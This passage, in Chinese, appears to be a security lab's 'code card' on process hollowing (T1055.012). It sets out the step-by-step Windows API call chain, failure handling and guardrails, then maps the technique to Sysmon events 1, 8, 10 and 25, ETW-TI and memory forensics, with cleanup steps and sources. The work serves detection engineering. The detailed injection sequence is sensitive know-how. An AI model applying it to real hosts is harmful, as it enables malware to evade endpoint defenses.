正常链路：`merge_config` 合并四层配置并校验（`config.loaded`）→ 读取并校验 `<HOST_EXE>`/`<PAYLOAD_PE>` 的 DOS/NT 签名、PE32+/AMD64、节表与 `SizeOfImage`（`pe.payload`）→ 解析 ntdll 三个导出 → `CreateProcessW(CREATE_SUSPENDED)`（`create.suspended`）→ `NtQueryInformationProcess(ProcessBasicInformation)` 取 `PebBaseAddress`（`pbi.ok`）→ `NtReadVirtualMemory(PEB+0x10)` 读 `ImageBaseAddress`（`peb.read`）→ `NtUnmapViewOfSection`（`unmap.ok`）→ `VirtualAllocEx(原基址, SizeOfImage, PAGE_READWRITE)` → 本地拼装与按 `.reloc` 重定位（`image.ready`）→ `WriteProcessMemory` 写 PE 头与各节（`write.headers`、`write.section`）→ `VirtualProtectEx` 按节降权与 `FlushInstructionCache`（`flush.ok`）→ `GetThreadContext`/`SetThreadContext(Rcx=EA)`（`context.ok`）→ `ResumeThread`（`thread.resumed`）→ `WaitForSingleObject` + `GetExitCodeProcess`（`process.exited`）→ 守卫关闭线程与进程句柄，退出 0。自备测试载荷正常退出（退出码 0）时进程退出 0；载荷返回非 0 时记 `process.exited` 并退出 2。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 命令行未知参数、缺值、`--wait-ms` 非整数或越界 | 合并阶段拒绝，不创建子进程 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config`/`CSKF_CONFIG` 路径不存在或不可读 | 合并阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错误、BOM、重复键、顶层非对象、非 UTF-8、超 1 MiB 或尾随内容 | 读配置阶段拒绝 | 3 | `E_JSON`（`fatal`） |
| JSON 字段类型不符（应为字符串却给数字等） | 合并阶段拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 未显式提供 `<HOST_EXE>` 或 `<PAYLOAD_PE>`，仅靠编译期占位符默认值 | 校验阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| 路径超 260 字符、非法 UTF-8、两路径相同，或位于系统目录/Program Files | 护栏拒绝，不读取 PE、不创建子进程 | 1 | `E_ARG`（`fatal`） |
| 文件不存在、不可读或超过 64 MiB | 读文件阶段拒绝 | 1 | `E_NOT_FOUND`（`fatal`） |
| DOS/NT 签名错误、`e_lfanew` 越界、非 PE32+/AMD64、DLL、`SizeOfImage` 不合理、节表越界或入口 RVA 越界 | PE 头校验拒绝，不创建子进程 | 3 | `E_VERIFY`（`fatal`） |
| `<PAYLOAD_PE>` 含导入目录、延迟导入或 CLR 头 | 拒绝加载并提示需提供无外部导入的最小测试 PE | 3 | `E_VERIFY`（`fatal`） |
| 跨基址（`delta != 0`）但无重定位表、已剥离重定位或含不支持的重定位类型 | 本地映像拼装阶段拒绝，随后终止挂起子进程 | 3 | `E_VERIFY`（`image.ready`） |
| `CreateProcessW` 返回 `ERROR_ACCESS_DENIED` | 记失败退出，无子进程产生 | 4 | `E_PERM`（`create.suspended`） |
| `NtQueryInformationProcess`/`NtReadVirtualMemory` 返回 `STATUS_ACCESS_DENIED` 或 `STATUS_INVALID_HANDLE` | 守卫 `TerminateProcess` 已挂起子进程并等待回收，关闭句柄 | 4 | `E_PERM` |
| `NtUnmapViewOfSection` 返回 `STATUS_NOT_MAPPED_VIEW`（`0xC0000019`）或其他非成功 NTSTATUS | 不继续分配与写入；守卫终止挂起子进程 | 2 或 4（拒绝访问时） | `E_INTERNAL`/`E_PERM`（`unmap.ok`） |
| `VirtualAllocEx` 失败或返回地址不等于原基址 | 拒绝跨基址写入；释放已分配页；守卫终止挂起子进程 | 4（拒绝访问）或 2 | `E_PERM`/`E_INTERNAL`（`alloc.ok`） |
| `WriteProcessMemory` 失败或短写 | 释放远程页；守卫终止挂起子进程 | 4（拒绝访问）、3（短写）或 2 | `E_PERM`/`E_VERIFY`/`E_INTERNAL` |
| `VirtualProtectEx`、`GetThreadContext`、`SetThreadContext` 或 `ResumeThread` 失败 | 释放远程页；因尚未 `ResumeThread`，守卫 `TerminateProcess` 挂起子进程 | 2 或 4（拒绝访问时） | `E_INTERNAL`/`E_PERM` |
| 子进程启用 CFG/CET/ACG 等缓解策略 | 私有可执行页写入或执行可能被策略拦截，本卡未在启用该类策略的目标上实测 | 2（或按实际错误） | `E_INTERNAL` |
| `WaitForSingleObject` 超时或失败 | 记 WARN，`TerminateProcess` 本卡创建的测试子进程并等待回收，不留受篡改测试进程 | 2 | `E_TIMEOUT`（超时）/`E_INTERNAL`（`terminate.ok`） |
| 子进程正常退出但退出码非 0 | 记 `process.exited` 及退出码，按失败返回 | 2 | `E_INTERNAL` |
| `--selftest` | 只校验配置、路径与 PE 头并输出样例日志行，不调用 `CreateProcessW`、不接触任何进程 | 0/1/3 | `selftest.begin`/`selftest.log`/`selftest.ok` |

## 对应检测观测

以下观测点按 Microsoft Learn、Sysinternals Sysmon 说明与库内检测资料整理；本卡只做静态撰写与核对，未编译、未运行注入代码，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命名以 `sysmon64 -s` 输出和部署配置为准，命中条件与阈值需在隔离靶场核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[进程幽灵化-hollowing 家族拆解注释](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)。

- **Sysmon 事件 ID 25（ProcessTampering）**：`Microsoft-Windows-Sysmon/Operational`，Sysmon 13.0 / schema 4.50 引入，用于发现 hollow 与 herpaderp 一类进程映像变更。字段含 `RuleName`、`UtcTime`、`ProcessGuid`、`ProcessId`、`Image`、`Type`、`User`；`Type` 常见值为 `Image is replaced`（另有 `Image is locked`、`File is locked` 等表述，以实际 schema 为准）。本卡调用 `NtUnmapViewOfSection` 并写入新 PE 后可触发该事件，`Image` 为 `<HOST_EXE>` 的路径；事件不含命令行、父进程与哈希，需用 `ProcessGuid` 关联事件 1/7/8/10。库内 [25_process_tampering/include_all.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/25_process_tampering/include_all.xml) 以 `<ProcessTampering onmatch="exclude"></ProcessTampering>` 采集全部事件，`exclude_unknown_process.xml` 等提供按 `Image` 排除噪声的示例；Sysmon 官方说明见 [SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md) 的 Event ID 25 一节。误报与盲区：浏览器、开发工具和更新器可能触发事件 25；并非所有镂空变体都会被检出，规则排除项会成为盲区（库内 `进程注入家族：检测映射` 第 1、2、5 节）。
- **Sysmon 事件 ID 1（ProcessCreate）与安全日志 4688**：进程创建时记录 `ProcessGuid`、`ProcessId`、`Image`、`ParentImage`、`ParentProcessId`、`CommandLine`、`Hashes`、`OriginalFileName`、`User` 等；4688 需开启「审核进程创建」及命令行采集。本卡创建的子进程 `Image`/`CommandLine` 指向 `<HOST_EXE>`，进程创建瞬间其磁盘映像与哈希都是宿主本身；`CREATE_SUSPENDED` 在事件 1/4688 中不直接体现，事件 25 与后续内存取证才能揭示替换。库内 [Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md) 记录了 4688 与 Sysmon 1 的分工。
- **Sysmon 事件 ID 8（CreateRemoteThread）与 10（ProcessAccess）**：本卡不调用 `CreateRemoteThread`，正常路径不产生事件 8；若出现事件 8，说明存在其它注入行为，应另行排查。事件 10 记录打开进程时的 `SourceImage`、`SourceProcessId`、`TargetImage`、`TargetProcessId`、`GrantedAccess`、`CallTrace` 等：本卡对子进程的操作涉及 `PROCESS_VM_READ`（`0x10`）、`PROCESS_VM_OPERATION`（`0x8`）、`PROCESS_VM_WRITE`（`0x20`）权限组合与父进程写子进程的 `CallTrace`，是关联线索。注意 `CreateProcessW` 返回的句柄本身是否产生 Sysmon 10 需按实际采集核对（写卡时回填）。
- **4688 与模块加载差异、映像路径与内存内容不符**：进程列表、`QueryFullProcessImageNameW`/`GetProcessImageFileName` 与 `Image` 字段显示 `<HOST_EXE>` 路径，Sysmon 1 记录的 `Hashes` 对应宿主磁盘文件；而内存中 `PEB.ImageBaseAddress` 处的 DOS/NT 头、节内容、入口点与 `<PAYLOAD_PE>` 一致，磁盘哈希与内存映像哈希不符。由于本卡不走 `LoadLibrary`，载荷不会进入该进程模块列表，也不产生对应的 Sysmon 7 `ImageLoad`（除非 `<PAYLOAD_PE>` 自身在恢复后动态加载模块），因此「模块列表缺少与入口代码对应的映像」与「进程路径指向的文件哈希和内存代码不匹配」是核心判据。库内 [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 第 6 节给出 PEB/映像一致性验证思路。
- **ETW-TI 与内存侧遥测**：具备内核回调或 `Microsoft-Windows-Threat-Intelligence` 专用消费者能力的 EDR 可观测 `NtUnmapViewOfSection`、`NtAllocateVirtualMemory`、`NtWriteVirtualMemory`、`NtSetContextThread`、`NtResumeThread`；普通 Sysmon/ETW 会话收不到 ETW-TI。内存取证可比对 `VirtualQueryEx` 的 `MEM_PRIVATE` + `PAGE_EXECUTE*` 区间与原宿主映像节，本卡按节降权后仍会留下私有可执行页（与 `MEM_IMAGE` 类型不一致）。进程缓解策略（ACG/CET）对本卡私有可执行页的影响未在靶场实测（写卡时回填）。
- **本程序自产日志与命令行**：工具进程启动时有 Sysmon 1/4688，`CommandLine` 含 `--host`、`--payload`、`--wait-ms`；`stderr` JSON Lines 事件顺序可与主机遥测按时间与子进程 PID 对齐；程序不写目标磁盘文件、不建立网络连接、不写注册表、不创建服务或计划任务。
- **ATT&CK 回填**：`T1055.012`（Process Injection: Process Hollowing，父技术 `T1055` Process Injection，战术 Stealth/TA0005 与 Privilege Escalation/TA0004；[官方页](https://attack.mitre.org/techniques/T1055/012/)）。库内 [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 第 3 节记录 `Start-Hollow` 与 Go 变体的预期现象；[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 第 1 节给出 Process Hollowing 行。SIGMA/具体检测规则命中阈值、Sysmon 25 在本卡调用链上的实际触发条件与字段枚举：**写卡时回填**（未在本机实测）。

## 清理与回滚

- 程序内清理：失败且未 `ResumeThread` 时，守卫调用 `TerminateProcess(hProcess, 1)` + `WaitForSingleObject(hProcess, 5000)` 结束本卡挂起创建的子进程，释放远程页并关闭 `hThread`、`hProcess`；等待超时或失败时程序显式终止自建子进程。编译产生的可执行文件不提交入库。
- 手工复核与结束残留进程：若工具被强行终止，挂起子进程可能残留，按 PID 只结束本卡创建的测试子进程，例如 `taskkill /PID 1234 /F` 或 PowerShell `Stop-Process -Id 1234 -Force`（示例数字换成该子进程的实际 PID）；不要按映像名批量结束系统进程。结束后地址空间由系统回收。最稳妥做法是关闭隔离虚拟机并恢复测试前快照。
- 删除测试文件与日志：删除隔离靶场中的自备 `<HOST_EXE>`、`<PAYLOAD_PE>`、编译产物 `ProcessHollowing.exe` 与 `.obj`、临时配置 `cskf.json`、重定向的 `stderr` 日志与自检脚本；核对工作目录与仓库中只保留本卡 Markdown，没有二进制、PE 样本、日志与脚本。
- 清理环境变量与配置：PowerShell `Remove-Item Env:CSKF_HOST_EXE, Env:CSKF_PAYLOAD_PE, Env:CSKF_LOG_LEVEL, Env:CSKF_CONFIG`（或逐个 `Remove-Item Env:CSKF_*`），Bash `unset CSKF_HOST_EXE CSKF_PAYLOAD_PE CSKF_LOG_LEVEL CSKF_CONFIG`，并在新开 shell 中用 `Get-ChildItem Env:CSKF_*` 确认不存在。
- 恢复观测配置：若为采集事件临时调整过 Sysmon 配置，用 `sysmon64 -c` 加备份配置文件路径重新加载或恢复快照，删除采集到的 evtx 副本与临时日志，复核 Sysmon 配置与测试前一致、无本卡工具与测试子进程残留。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层配置注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-20 需求行、调用链与检测观测要求；本次只写卡文件，未改 README 与交接表。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-20 行。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[进程幽灵化-hollowing 家族拆解注释](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)：Process Hollowing 调用链与检测映射、ETW-TI 可见性边界、PEB/映像一致性验证。
- [Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)：4688、Sysmon 1/8/10/25 分工与配置。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)：T1055.012 的 Atomic Red Team 静态对照。
- [SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md)：Event ID 25 ProcessTampering 说明与事件编号表。

### 官方文档与标准（取得日期 2026-12-22）

| 来源 | 标题与发布者 | 原始地址 | 版本 | 核对内容 |
| --- | --- | --- | --- | --- |
| Microsoft Learn | CreateProcessW（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessw> | 文档页 2026-12-22 核对 | `CREATE_SUSPENDED` 语义、主线程挂起与 `PROCESS_INFORMATION` 句柄 |
| Microsoft Learn | ZwQueryInformationProcess / PROCESS_BASIC_INFORMATION（Microsoft，WDK） | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-zwqueryinformationprocess> | WDK 文档，2026-12-22 核对 | `ProcessBasicInformation=0`、PBI 布局、`STATUS_INFO_LENGTH_MISMATCH` `0xC0000004` |
| Microsoft Learn | ZwUnmapViewOfSection（Microsoft，WDK） | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwunmapviewofsection> | WDK 文档，2026-12-22 核对 | 解除进程地址空间中的映像视图与权限失败分支 |
| Microsoft Learn | VirtualAllocEx / WriteProcessMemory / VirtualProtectEx / FlushInstructionCache（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualallocex> | 文档页 2026-12-22 核对 | 远程分配基址与 `MEM_COMMIT|MEM_RESERVE`、`PROCESS_VM_OPERATION`/`PROCESS_VM_WRITE` 权限、保护常量 |
| Microsoft Learn | GetThreadContext / SetThreadContext / ResumeThread（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-setthreadcontext> | 文档页 2026-12-22 核对 | x64 `CONTEXT` 与 `CONTEXT_FULL`、`ResumeThread` 返回旧挂起计数 |
| Microsoft Learn | Sysmon events / Sysmon（Microsoft Sysinternals） | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | v15.31（2026-12-15 页面版本） | 事件 1/8/10/25 语义、Schema 与 `<ProcessTampering>` 过滤 |
| MITRE ATT&CK | Process Injection: Process Hollowing（MITRE） | <https://attack.mitre.org/techniques/T1055/012/> | 页面版本 2.0（2026-12-22 核对） | `T1055.012` 定义、战术与检测/缓解方向 |
| Sysmon Community Guide | Process Tampering（TrustedSec） | <https://github.com/trustedsec/SysmonCommunityGuide/blob/master/chapters/process-tampering.md> | 2026-12-22 核对 | 事件 25 字段（`ProcessGuid`、`ProcessId`、`Image`、`Type`）与误报来源 |

未在官方文档中取得稳定结论或未在本机实测的事项：`NtUnmapViewOfSection` 在挂起子进程上的全部失败码分布、不同 Windows 版本挂起主线程初始 `Rip` 与 `Rcx` 语义及加载器重算入口的时机、`CONTEXT.Rcx` 写入后能否在所有版本稳定进入载荷入口、Sysmon 25 在本卡调用链上的实际触发类型与字段枚举、ACG/CET 策略下的实际拦截表现、事件 10 的实际 `GrantedAccess` 值与 `CallTrace` 表现，均留待隔离靶场回填；本卡证据状态为「文档核对」，不写成靶场实测。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、事件编号、API 名称、Windows SDK/MSVC 版本号、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；第三方文档的完整内容与使用条款以对应 URL 为准。文中不包含真实地址、令牌、凭据、密钥、主机名与真实恶意 PE，示例路径、基址、PID 与日志时间戳均为虚构。

取得日期：2026-12-22。
